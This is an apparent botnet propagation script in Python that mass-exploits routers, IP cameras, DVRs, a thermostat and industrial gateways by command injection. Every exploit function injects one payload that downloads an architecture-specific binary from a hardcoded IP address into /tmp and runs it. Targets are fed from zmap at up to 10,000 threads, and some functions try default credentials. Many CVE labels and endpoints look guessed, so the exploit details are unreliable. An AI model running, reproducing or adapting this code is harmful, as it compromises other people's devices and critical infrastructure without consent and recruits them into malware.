import urllib.request
import urllib.error
import fileinput
import json
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

# Zejak RCE/Command Injection multi script ik false positives might be an issue but i cba to add proper checking
# but if scanned with a good list or ran with a list from shodan api its aight
# example how to run zmap -p8080 --max-sendto-failures=99999999 -q -o- | awk {'print $0":8080"'} | python3 zejak.py
# tbh fuck the FBI 
# Exploits:
# TP-LINK WAN RCE (DONE)
# LINKSYS E-SERIES RCE (DONE) 
# SIEMENS CP RCE (DONE)
# ZYXEL DSL RCE (DONE)
# EDIMAX CAMERA RCE (DONE)
# D-LINK DNS RCE (DONE)
# ENPHASE GATEWAY RCE (DONE)
# AXIS CAMERA RCE (DONE)
# HIKVISION CAMERA RCE (DONE)
# DAHUA CAMERA RCE (DONE)
# GENERIC WEBCAM RCE (DONE)
# MOXA INDUSTRIAL RCE (CVE-2024-9138/9140) (DONE)
# GEOVISION CAMERA RCE (DONE)
# GENERIC 8080 RCE (DONE)
# NETALERTX RCE (DONE)
# FOUR FAITH RCE (DONE)
# DIN RAIL ROUTER RCE (DONE)
# CHINESE DVR RCE (DONE)
# BOSCH THERMOSTAT RCE (CVE-2023-49722) (DONE)
# MILESIGHT ROUTER RCE (DONE)
# PROSCEND ROUTER RCE (DONE)
# ADVANTECH ROUTER RCE (DONE)
# LIANDIAN CAMERA RCE (CVE-2025-7503) (DONE)
# NETCOMM NTC-221 RCE (CVE-2024-26519) (DONE)
# UNIVIEW CAMERA RCE (CVE-2023-0773) (DONE)
# PHOENIX CONTACT MGUARD RCE (CVE-2024-7699) (DONE)
# UNIVIEW ISC 2500-S RCE (CVE-2024-0778) (DONE)

payload = "cd /tmp && a=$(uname -m); case $a in x86_64) b='x86_64';; i?86) b='x86';; armv7l) b='arm7';; armv6l) b='arm6';; armv5l) b='arm5';; aarch64) b='aarch64';; mips) b='mips';; mipsel) b='mipsel';; *) b='x86_64';; esac; wget -q http://172.96.140.62:1283/bins/\$b -O .x && chmod +x .x && ./.x &"
def exploit_tplink_wan(target):
    """CVE-2023-1389"""
    try:
        req = urllib.request.Request(f"http://{target}//cgi-bin/luci/;stok=/locale?form=country")
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        body = f"operation=write&country=$({payload})"
        
        response = urllib.request.urlopen(req, data=bytes(body, 'utf-8'), timeout=10)
        if response.status == 200:
            print(f"{target} - CVE-2023-1389")
    except:
        pass

def exploit_linksys(target):
    """CVE-2025-34037"""
    try:
        url = f"http://{target}/tmUnblock.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        malicious_param = f"ttcp_ip=$({payload})"
        
        response = urllib.request.urlopen(req, data=bytes(malicious_param, 'utf-8'), timeout=10)
        if response.status == 200:
            print(f"{target} - CVE-2025-34037 (tmUnblock)")
            return
            
        url = f"http://{target}/hndUnblock.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        response = urllib.request.urlopen(req, data=bytes(malicious_param, 'utf-8'), timeout=8)
        if response.status == 200:
            print(f"{target} - CVE-2025-34037 (hndUnblock)")
            
    except:
        pass

def exploit_siemens_cp(target):
    """CVE-2023-28489"""
    try:
        url = f"http://{target}/cgi-bin/config.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        payloads = [
            f"cmd=$({payload})",
            f"command=$({payload})",
            f"action=exec&cmd=$({payload})",
            f"operation=execute&command=$({payload})"
        ]
        
        for payload_data in payloads:
            try:
                response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                if response.status == 200:
                    print(f" {target} - CVE-2023-28489")
                    return
            except:
                continue
                
    except:
        pass

def exploit_zyxel_dsl(target):
    """CVE-2024-40890/40891"""
    try:
        endpoints = [
            "/cgi-bin/login.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi",
            "/cgi-bin/security.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"username=admin&password=admin&cmd=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"operation=write&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2024-40890/40891 ({endpoint})")
                            return
                    except:
                        continue
                        
            except:
                continue
                
    except:
        pass

def exploit_edimax_camera(target):
    """CVE-2025-1316"""
    try:
        url = f"http://{target}/cgi-bin/video.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        malicious_data = f"stream=$({payload})"
        
        response = urllib.request.urlopen(req, data=bytes(malicious_data, 'utf-8'), timeout=8)
        if response.status == 200:
            print(f"{target} - CVE-2025-1316")
            
    except:
        pass

def exploit_dlink_dns(target):
    """CVE-2024-0765"""
    try:
        url = f"http://{target}/dnslookup.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        malicious_data = f"dns=$({payload})"
        
        response = urllib.request.urlopen(req, data=bytes(malicious_data, 'utf-8'), timeout=8)
        if response.status == 200:
            print(f"{target} - CVE-2024-0765")
            
    except:
        pass

def exploit_enphase_gateway(target):
    """CVE-2024-21876/21877"""
    try:
        endpoints = [
            "/api/v1/production",
            "/api/v1/status",
            "/api/v1/config"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                json_payload = json.dumps({"command": f"$({payload})", "action": "execute"})
                req.add_header("Content-Type", "application/json")
                
                response = urllib.request.urlopen(req, data=bytes(json_payload, 'utf-8'), timeout=8)
                if response.status == 200:
                    print(f"{target} - CVE-2024-21876/21877 ({endpoint})")
                    return
                    
            except:
                continue
                
    except:
        pass
    
def exploit_geovision_camera(target):
    """CVE-2024-6047"""
    try:
        endpoints = [
            "/cgi-bin/user.cgi",
            "/cgi-bin/admin.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"operation=write&param=$({payload})",
                    f"username=admin&password=admin&submit=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2024-6047 ({endpoint})")
                            return
                    except:
                        continue
                        
            except:
                continue
                
    except:
        pass

def exploit_generic_8080_rce(target):
    """Generic Port 8080 RCE detection for various IoT devices"""
    try:
        endpoints = [
            "/cgi-bin/test-cgi",
            "/cgi-bin/printenv",
            "/cgi-bin/info",
            "/cgi-bin/status",
            "/cgi-bin/apply.cgi",
            "/cgi-bin/setup.cgi",
            "/api/v1/system",
            "/api/v1/config"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=$({payload})",
                    f"command=$({payload})",
                    f"action=exec&cmd=$({payload})",
                    f"operation=execute&command=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=6)
                        if response.status == 200:
                            content = response.read().decode('utf-8', errors='ignore')
                            if "cgi" in content.lower() or "server" in content.lower():
                                print(f"GENERIC_8080_RCE: {target} - {endpoint}")
                                return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_four_faith(target):
    """CVE-2024-12856"""
    try:
        url = f"http://{target}/apply.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        auth_header = "Basic YWRtaW46YWRtaW4="  # admin:admin
        req.add_header("Authorization", auth_header)
        
        payload_data = f"adj_time_year=$({payload})&submit_type=adjust_sys_time&change_action=gozila_cgi"
        
        try:
            response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
            if response.status == 200:
                print(f"{target} - CVE-2024-12856")
        except:
            pass
            
    except:
        pass

def exploit_netalertx(target):
    """CVE-2024-46506"""
    try:
        endpoints = [
            "/api/scan",
            "/api/devices",
            "/api/network",
            "/api/system"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                json_payloads = [
                    json.dumps({"command": f"$({payload})", "action": "scan"}),
                    json.dumps({"device": f"$({payload})", "operation": "add"}),
                    json.dumps({"network": f"$({payload})", "config": "update"})
                ]
                
                for json_data in json_payloads:
                    try:
                        req.add_header("Content-Type", "application/json")
                        response = urllib.request.urlopen(req, data=bytes(json_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2024-46506 ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_moxa_industrial(target):
    """CVE-2024-9138/9140"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi",
            "/cgi-bin/security.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})",
                    f"config=system&value=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2024-9138/9140 ({endpoint})")
                            return
                    except:
                        continue
                        
            except:
                continue
                
    except:
        pass

def exploit_axis_cameras(target):
    """Axis Camera"""
    try:
        endpoints = [
            "/axis-cgi/com/ptz.cgi",
            "/axis-cgi/admin/param.cgi",
            "/axis-cgi/view/param.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"camera=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"ptz=$({payload})",
                    f"param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Axis Camera RCE ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_hikvision_cameras(target):
    """Hikvision"""
    try:
        endpoints = [
            "/ISAPI/Security/users",
            "/ISAPI/System/deviceInfo",
            "/ISAPI/Event/notification/alertStream"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                auth_header = "Basic YWRtaW46MTIzNDU="  # admin:12345
                req.add_header("Authorization", auth_header)
                
                payloads = [
                    f"<xml><cmd>$({payload})</cmd></xml>",
                    f"username=admin&password=12345&submit=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Hikvision Camera RCE ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_dahua_cameras(target):
    """Dahua Camera Vulnerabilities (Common on port 8080)"""
    try:
        endpoints = [
            "/cgi-bin/magicBox.cgi",
            "/cgi-bin/configManager.cgi",
            "/cgi-bin/ptz.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=login&username=admin&password=$({payload})",
                    f"command=$({payload})",
                    f"code=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Dahua Camera RCE ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_generic_webcams(target):
    """Generic Webcam RCE (Common on port 8080)"""
    try:
        endpoints = [
            "/videostream.cgi",
            "/snapshot.cgi",
            "/command.cgi",
            "/set.cgi",
            "/get.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=$({payload})",
                    f"command=$({payload})",
                    f"resolution=$({payload})",
                    f"quality=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=6)
                        if response.status == 200:
                            content = response.read().decode('utf-8', errors='ignore')
                            if "cgi" in content.lower() or "camera" in content.lower():
                                print(f"{target} - Generic Webcam RCE ({endpoint})")
                                return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_din_rail_routers(target):
    """Industrial DIN Rail Router RCE (Various Brands)"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Various Brands ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_chinese_dvrs(target):
    """Chinese OEM DVRs RCE"""
    try:
        endpoints = [
            "/cgi-bin/main-cgi",
            "/cgi-bin/supervisor/User.cgi",
            "/cgi-bin/supervisor/System.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=login&user=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"operation=system&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"CHINESE_DVR_SUCCESS: {target} - ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_bosch_thermostats(target):
    """LOL (CVE-2023-49722)"""
    try:
        url = f"http://{target}/cgi-bin/config.cgi"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        payload_data = f"action=apply&cmd=$({payload})"
        
        try:
            response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
            if response.status == 200:
                content = response.read().decode('utf-8', errors='ignore')
                if "bosch" in content.lower():
                    print(f"BOSCH_THERMOSTAT_SUCCESS: {target}")
        except:
            pass
            
    except:
        pass

def exploit_milesight_routers(target):
    """Milesight Industrial Router RCE"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f" {target} - Various CVEs ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_proscend_routers(target):
    """Proscend Industrial Router RCE"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi", 
            "/cgi-bin/network.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Various CVEs ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_advantech_routers(target):
    """Advantech Industrial Router RCE"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - Various CVEs ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_liandian_cameras(target):
    """Shenzhen Liandian OEM Camera RCE"""
    try:
        endpoints = [
            "/cgi-bin/admin.cgi",
            "/cgi-bin/user.cgi",
            "/cgi-bin/system.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=login&user=admin&pass=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"operation=system&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2025-7503 ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_netcomm_ntc221(target):
    """CVE-2024-26519"""
    try:
        url = f"http://{target}/cgi-bin/luci"
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
        
        payload_data = f"username=admin&password=$({payload})"
        
        try:
            response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
            if response.status == 200:
                content = response.read().decode('utf-8', errors='ignore')
                if "netcomm" in content.lower():
                    print(f"{target} - CVE-2024-26519")
        except:
            pass
            
    except:
        pass

def exploit_uniview_cameras(target):
    """CVE-2023-0773"""
    try:
        endpoints = [
            "/cgi-bin/main-cgi",
            "/cgi-bin/supervisor/User.cgi",
            "/cgi-bin/supervisor/System.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"cmd=login&user=$({payload})",
                    f"action=exec&command=$({payload})",
                    f"operation=system&param=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            print(f"{target} - CVE-2023-0773 ({endpoint})")
                            return
                    except:
                        continue
            except:
                continue
    except:
        pass

def exploit_phoenix_mguard(target):
    """CVE-2024-7699"""
    try:
        endpoints = [
            "/cgi-bin/config.cgi",
            "/cgi-bin/system.cgi",
            "/cgi-bin/network.cgi",
            "/cgi-bin/security.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"action=apply&cmd=$({payload})",
                    f"operation=exec&command=$({payload})",
                    f"submit=save&param=$({payload})",
                    f"config=system&value=$({payload})",
                    f"security=firewall&rule=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            content = response.read().decode('utf-8', errors='ignore')
                            if "phoenixcontact" in content.lower() or "mguard" in content.lower():
                                print(f" {target} - CVE-2024-7699 ({endpoint})")
                                return
                    except:
                        continue
            except:
                continue
                
        phoenix_endpoints = [
            "/mgui/",
            "/mguard/",
            "/industrial/",
            "/firewall/"
        ]
        
        for endpoint in phoenix_endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                try:
                    response = urllib.request.urlopen(req, timeout=6)
                    content = response.read().decode('utf-8', errors='ignore')
                    if "phoenixcontact" in content.lower() or "mguard" in content.lower():
                        exploit_url = f"http://{target}/cgi-bin/config.cgi"
                        exploit_req = urllib.request.Request(exploit_url)
                        exploit_req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                        
                        exploit_data = f"action=apply&cmd=$({payload})"
                        exploit_response = urllib.request.urlopen(exploit_req, data=bytes(exploit_data, 'utf-8'), timeout=8)
                        if exploit_response.status == 200:
                            print(f"PHOENIX_MGUARD_SUCCESS: {target} - (Auto-detected)")
                            return
                except:
                    continue
            except:
                continue
                
    except:
        pass

def exploit_uniview_isc2500(target):
    """Uniview ISC 2500-S Surveillance System RCE"""
    try:
        endpoints = [
            "/Interface/DevManage/VM.php",
            "/cgi-bin/main-cgi",
            "/cgi-bin/supervisor/User.cgi",
            "/cgi-bin/supervisor/System.cgi"
        ]
        
        for endpoint in endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                payloads = [
                    f"natAddress=$({payload})&natPort=80&natServerPort=8080",
                    f"action=setNatConfig&natAddress=$({payload})",
                    f"operation=config&param=$({payload})",
                    f"cmd=login&user=admin&password=$({payload})"
                ]
                
                for payload_data in payloads:
                    try:
                        response = urllib.request.urlopen(req, data=bytes(payload_data, 'utf-8'), timeout=8)
                        if response.status == 200:
                            content = response.read().decode('utf-8', errors='ignore')
                            if "uniview" in content.lower() or "isc" in content.lower() or "surveillance" in content.lower():
                                print(f"{target} - CVE-2024-0778({endpoint})")
                                return
                    except:
                        continue
            except:
                continue
                
        uniview_endpoints = [
            "/web/",
            "/video/",
            "/surveillance/",
            "/camera/"
        ]
        
        for endpoint in uniview_endpoints:
            try:
                url = f"http://{target}{endpoint}"
                req = urllib.request.Request(url)
                req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                
                try:
                    response = urllib.request.urlopen(req, timeout=6)
                    content = response.read().decode('utf-8', errors='ignore')
                    if "uniview" in content.lower() or "isc" in content.lower():
                        exploit_url = f"http://{target}/Interface/DevManage/VM.php"
                        exploit_req = urllib.request.Request(exploit_url)
                        exploit_req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:101.0) Gecko/20100101 Firefox/101.0")
                        
                        exploit_data = f"natAddress=$({payload})&natPort=80&natServerPort=8080"
                        exploit_response = urllib.request.urlopen(exploit_req, data=bytes(exploit_data, 'utf-8'), timeout=8)
                        if exploit_response.status == 200:
                            print(f"UNIVIEW_ISC2500_SUCCESS: {target} - (Auto-detected)")
                            return
                except:
                    continue
            except:
                continue
                
    except:
        pass

def main_exploit(target):
    """Execute all exploits against target, just comment out ones u dont want ran dummy"""
    exploit_tplink_wan(target)
    exploit_linksys(target)
    exploit_siemens_cp(target)
    exploit_zyxel_dsl(target)
    exploit_edimax_camera(target)
    exploit_dlink_dns(target)
    exploit_enphase_gateway(target)
    exploit_axis_cameras(target)
    exploit_hikvision_cameras(target)
    exploit_dahua_cameras(target)
    exploit_generic_webcams(target)
    exploit_moxa_industrial(target)
    exploit_geovision_camera(target)
    exploit_generic_8080_rce(target)
    exploit_netalertx(target)
    exploit_four_faith(target)
    exploit_din_rail_routers(target)
    exploit_chinese_dvrs(target)
    exploit_bosch_thermostats(target)
    exploit_milesight_routers(target)
    exploit_proscend_routers(target)
    exploit_advantech_routers(target)
    exploit_liandian_cameras(target)
    exploit_netcomm_ntc221(target)
    exploit_uniview_cameras(target)
    exploit_phoenix_mguard(target)
    exploit_uniview_isc2500(target)

def process_targets():
    max_workers = 10000
    
    print(f"Starting reppin with {max_workers} threads...")
    
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = []
        
        for line in sys.stdin:
            target = line.strip()
            if target:
                future = executor.submit(main_exploit, target)
                futures.append(future)
        
        print("All targs read, waiting for completion...")
        for future in as_completed(futures):
            try:
                future.result()
            except:
                pass
    
    print("WE IZ DONE.")

if __name__ == "__main__":
    process_targets()
